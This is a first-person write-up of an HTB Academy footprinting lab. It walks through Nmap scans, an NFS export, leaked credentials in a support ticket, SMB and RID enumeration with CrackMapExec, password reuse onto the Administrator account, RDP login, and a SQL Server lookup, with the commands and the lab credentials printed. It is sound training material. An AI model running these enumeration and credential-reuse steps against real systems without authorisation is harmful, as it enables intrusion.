# HTB Academy — Footprinting Lab (Medium)

**Target:** WINMEDIUM
**Operating System:** Windows Server 2019 (Build 17763)
**Tools:** Nmap, NFS, smbclient, rpcclient, CrackMapExec, FreeRDP, SQL Server Management Studio

## Objective

> Enumerate the server carefully and find the username "HTB" and its password. Then, submit this user's password as the answer.

The exercise also provided a hint:

> In SQL Management Studio, we can edit the last 200 entries of the selected database and read the entries accordingly. We also need to keep in mind, that each Windows system has an Administrator account.


---

## 1. Initial Enumeration

I started by enumerating the target using Nmap.

```bash
sudo nmap -p- -sS -n -Pn --min-rate 5000 --open -T4 10.129.202.41
```

The scan revealed:

| Port | Service |
|---|---|
| 111 | RPCbind |
| 135 | MSRPC |
| 139 | NetBIOS |
| 445 | SMB |
| 2049 | NFS |
| 3389 | RDP |
| 5985 | WinRM |
| 47001 | Windows Remote Management |
| 49664–49681 (selected ports) | Dynamic RPC |

### Mistake #1: Confusing RPCbind and NFS Ports

Initially, I was confused about why Nmap showed port `111` as open while the RPC information referenced port `2049`.

I learned that these services perform different functions:

- Port `111` runs RPCbind, which advertises the locations of RPC services.
- Port `2049` is commonly used for NFS.

An RPCbind response advertising NFS on port 2049 does not independently confirm that the port is reachable.

I verified it separately:

```bash
nmap -sV -p2049 10.129.202.41
```

The scan confirmed that port 2049 was open.

**Lesson learned:** Understand what each enumeration result represents instead of treating every port mentioned in the output as an independently verified open port.

---

## 2. NFS Enumeration

I enumerated the NFS services:

```bash
nmap --script nfs* -sV -p111 10.129.202.41
```

The scan revealed:

```text
nfs-showmount:
/TechSupport
```

It also displayed several files:

```text
ticket4238791283649.txt  0
ticket4238791283650.txt  0
ticket4238791283651.txt  0
...
```

### Mistake #2: Assuming the NFS Share Was Useless

Because the files displayed by Nmap had a size of zero bytes, I initially assumed there was nothing useful in the share.

This was incorrect.

The Nmap script displayed only a limited selection of files, not the entire directory.

I had confused a partial enumeration result with a complete filesystem listing.

### Correct Approach: Mount the NFS Export

I created a mount point:

```bash
sudo mkdir -p /mnt/techsupport
```

Then mounted the export read-only:

```bash
sudo mount -t nfs -o ro,vers=3 \
10.129.202.41:/TechSupport /mnt/techsupport
```

I listed the files:

```bash
sudo ls -lan /mnt/techsupport
```

This revealed many more ticket files.

One stood out:

```text
-rwx------ 1 4294967294 4294967294 1305 ticket4238791283782.txt
```

Unlike the other files, it contained 1,305 bytes.

### Mistake #3: Misunderstanding NFS Permissions

Initially, I received `Permission denied` when attempting to access a directory.

I was confused because the NFS share had been mounted successfully.

The file permissions were:

```text
-rwx------
```

This means:

- Owner: Read, write, execute.
- Group: No permissions.
- Others: No permissions.

The numeric UID and GID were:

```text
4294967294 4294967294
```

These values are commonly associated with an anonymous or unmapped NFS identity.

I discovered that reading the ticket without `sudo` failed, while using `sudo` succeeded.

```bash
sudo cat /mnt/techsupport/ticket4238791283782.txt
```

This showed that the server treated requests from my normal user and root differently.

The exact NFS identity-mapping configuration was not established, so I could not conclude whether root squashing was enabled.

**Lesson learned:** Successfully mounting an NFS export does not mean every local user can read its files. NFS permissions depend on server-side access checks and UID/GID handling.

---

## 3. Discovering Credentials in the Support Ticket

The nonempty ticket contained a support conversation about an SMTP configuration.

The relevant section was:

```text
smtp {
    host=smtp.web.dev.inlanefreight.htb
    #port=25
    ssl=true
    user="alex"
    password="lol123!mD"
    from="alex.g@web.dev.inlanefreight.htb"
}
```

This exposed credentials for the user `alex`.

### Mistake #4: Assuming Credentials Belonged Only to SMTP

At first, I treated these as SMTP-specific credentials.

However, the same username and password could potentially be valid for another service if credentials had been reused.

The important next step was to validate whether the credentials worked against the Windows machine.

---

## 4. SMB Enumeration

Before discovering the credentials, I had attempted anonymous SMB enumeration:

```bash
smbclient -N -L //10.129.202.41
```

This returned:

```text
NT_STATUS_ACCESS_DENIED
```

I also attempted RPC enumeration:

```bash
rpcclient -U "" -N 10.129.202.41
```

This failed as well.

### Mistake #5: Spending Too Much Time on Anonymous Access

I repeatedly investigated SMB and RPC even after anonymous authentication had been denied.

Although checking different protocols can be useful, I was not gaining new information.

Once I discovered the `alex` credentials, authenticated enumeration became a much more productive approach.

I ran:

```bash
smbclient -L //10.129.202.41 -U alex
```

Authentication succeeded.

The server exposed:

```text
ADMIN$
C$
devshare
IPC$
Users
```

Attempting to access `ADMIN$` returned:

```text
NT_STATUS_ACCESS_DENIED
```

However, the `Users` share was accessible.

### Exploring the Users Share

```bash
smbclient //10.129.202.41/Users -U alex
```

Inside smbclient:

```text
cd alex
ls
```

The directory contained:

```text
Desktop
Documents
Downloads
AppData
devshare
TechSupport
```

I investigated the `devshare` directory.

```text
cd devshare
ls
```

It contained:

```text
important.txt
```

I downloaded it:

```text
get important.txt
```

The file contained:

```text
sa:87N1ns@slls83
```

This appeared to be a SQL Server administrator credential.

---

## 5. SQL Server Investigation

The exercise hint mentioned SQL Server Management Studio, so the discovered `sa` credentials appeared relevant.

I checked the common SQL Server port:

```bash
nmap -sV -p1433 10.129.202.41
```

The result was:

```text
1433/tcp closed ms-sql-s
```

### Mistake #6: Assuming SQL Server Was Not Available

Because port 1433 was closed, I initially thought SQL Server might not be running.

However, SQL Server can be configured to use other ports or local connection protocols.

Later, inside the Windows environment, I confirmed that:

```text
SQL Server (MSSQLSERVER) — Running
```

The TCP/IP protocol was disabled.

This explained why I could not reach the database through the usual external TCP port.

**Lesson learned:** A closed TCP port does not necessarily mean the underlying application is not installed or running. A service may only accept local connections.

---

## 6. Using CrackMapExec for Windows Enumeration

I used CrackMapExec to enumerate Windows accounts with the valid `alex` credentials.

```bash
crackmapexec smb 10.129.202.41 \
-u alex -p 'lol123!mD' --rid-brute
```

Authentication succeeded:

```text
[+] WINMEDIUM\alex:lol123!mD
```

The RID enumeration revealed:

```text
500: WINMEDIUM\Administrator
501: WINMEDIUM\Guest
503: WINMEDIUM\DefaultAccount
504: WINMEDIUM\WDAGUtilityAccount
1001: WINMEDIUM\alex
1002: WINMEDIUM\SQLServer2005SQLBrowserUser$WINMEDIUM
```

### Understanding RID Enumeration

Windows accounts are identified by Security Identifiers (SIDs).

A Relative Identifier (RID) is the final component of a SID.

The built-in Administrator account commonly has RID `500`.

Although CrackMapExec described the operation as RID brute forcing, this was not password brute forcing. It was enumerating account identifiers.

### The Important Connection

At this point, I remembered the exercise hint:

> We also need to keep in mind, that each Windows system has an Administrator account.

I had discovered:

1. A password labeled for SQL Server's `sa` account.
2. A Windows Administrator account.
3. A hint explicitly referencing Administrator.

This suggested testing whether the same password had been reused.

---

## 7. Credential Reuse and Administrative Access

I tested the discovered password against the local Windows Administrator account.

```bash
crackmapexec smb 10.129.202.41 \
-u Administrator -p '87N1ns@slls83' --local-auth
```

The result was:

```text
[+] WINMEDIUM\Administrator:87N1ns@slls83 (Pwn3d!)
```

The credentials worked.

CrackMapExec also identified administrative privileges.

### Mistake #7: Overlooking Password Reuse

Earlier, I had focused on using the `sa` password exclusively for SQL Server authentication.

I had not considered that the same password might be used by a Windows account.

The exercise hint was pointing toward this connection.

**Lesson learned:** Credentials found during enumeration may be relevant to more than the service where they were discovered. Password reuse can create a path from one account or service to another.

---

## 8. Remote Desktop Access

With valid Administrator credentials, I connected to the target through RDP.

```bash
xfreerdp /v:10.129.202.41 \
/u:Administrator \
/d:WINMEDIUM \
/cert:ignore
```

The connection succeeded.

I now had access to the Windows desktop as Administrator.

---

## 9. SQL Server Management Studio Troubleshooting

I launched SQL Server Management Studio 18 using:

```text
C:\Program Files (x86)\Microsoft SQL Server Management Studio 18\Common7\IDE\Ssms.exe
```

### Mistake #8: Focusing on SQL Server Connection Errors Instead of the Windows Account

Initially, I connected to Windows through RDP using the `alex` account.

I then attempted to access SQL Server through SQL Server Management Studio using both SQL Server Authentication and Windows Authentication.

These attempts produced errors including:

```text
Microsoft SQL Server, Error: 233
```

and:

```text
Microsoft SQL Server, Error: 18456
```

Error 233 indicated that the connection was terminated during the login process.

Error 18456 indicated that SQL Server rejected a login attempt.

I initially suspected problems with the SQL Server instance, authentication configuration, or network protocols.

To investigate, I checked Windows Services and confirmed that:

```text
SQL Server (MSSQLSERVER) — Running
```

I also discovered that TCP/IP was disabled, although local Shared Memory connections were available.

Despite these checks, I could not successfully authenticate to the database.

### What I Realized

The important difference was the Windows account I was using.

I had initially been working as:

```text
WINMEDIUM\alex
```

However, I had subsequently discovered valid credentials for:

```text
WINMEDIUM\Administrator
```

The exercise hint had explicitly mentioned the Windows Administrator account.

Instead of continuing to troubleshoot the SQL Server connection as `alex`, I switched to the Administrator account through RDP.

### Successful Connection as Administrator

After logging into Windows as Administrator, I launched SQL Server Management Studio again.

I used the following settings:

```text
Server type: Database Engine
Server name: WINMEDIUM
Authentication: Windows Authentication
```

The connection succeeded.

SSMS displayed:

```text
WINMEDIUM
SQL Server 15.0.2000.5
```

This confirmed that the Administrator Windows identity had the necessary SQL Server access.

Although I did not determine the exact server-side reason for every earlier authentication error, switching from `alex` to `Administrator` was the decisive change that allowed me to connect.

**Lesson learned:** When troubleshooting SQL Server authentication, consider the Windows security identity being used. Windows Authentication depends on the current account's permissions, and administrative access to Windows can provide a different SQL Server authentication context.

---

## 10. Finding the HTB Account

Inside SQL Server Management Studio, I navigated to:

```text
Databases
└── accounts
    └── Tables
        └── dbo.devsacc
```

The exercise hint mentioned viewing the last 200 entries.

I right-clicked:

```text
dbo.devsacc
```

Then selected:

**Edit Top 200 Rows**

This displayed the database records.

I located the requested `HTB` account and retrieved its password.

**Exercise completed.**

The final password is intentionally omitted from this public write-up.

---

## 11. Summary of Mistakes and Lessons

| Mistake | What I learned |
|---|---|
| Confused RPCbind with NFS | RPCbind advertises RPC services; NFS provides file access |
| Assumed zero-byte Nmap results meant an empty share | Enumeration scripts may return incomplete listings |
| Misunderstood NFS permissions | Mount access and file permissions are separate |
| Assumed SMTP credentials were only useful for SMTP | Credentials may be reused across services |
| Repeated anonymous SMB/RPC checks | Change strategy when enumeration stops producing information |
| Assumed closed port 1433 meant SQL Server was unavailable | SQL Server can accept local connections without exposing TCP |
| Focused only on the `sa` account | Credential reuse may reveal another authentication path |
| Focused on SQL Server errors while logged in as `alex` | The Windows account used for authentication can determine database access |

---

## 12. Attack Path

```text
Initial Nmap Scan
       |
       v
RPCbind / NFS Discovery
       |
       v
/TechSupport Export
       |
       v
Mount NFS Share
       |
       v
Nonempty Support Ticket
       |
       v
alex Credentials
       |
       v
Authenticated SMB Enumeration
       |
       v
devshare / important.txt
       |
       v
sa Password Discovered
       |
       v
CrackMapExec RID Enumeration
       |
       v
Windows Administrator Identified
       |
       v
Credential Reuse Confirmed
       |
       v
Administrator RDP Login
       |
       v
SSMS Windows Authentication
       |
       v
accounts.dbo.devsacc
       |
       v
HTB Password Retrieved
```
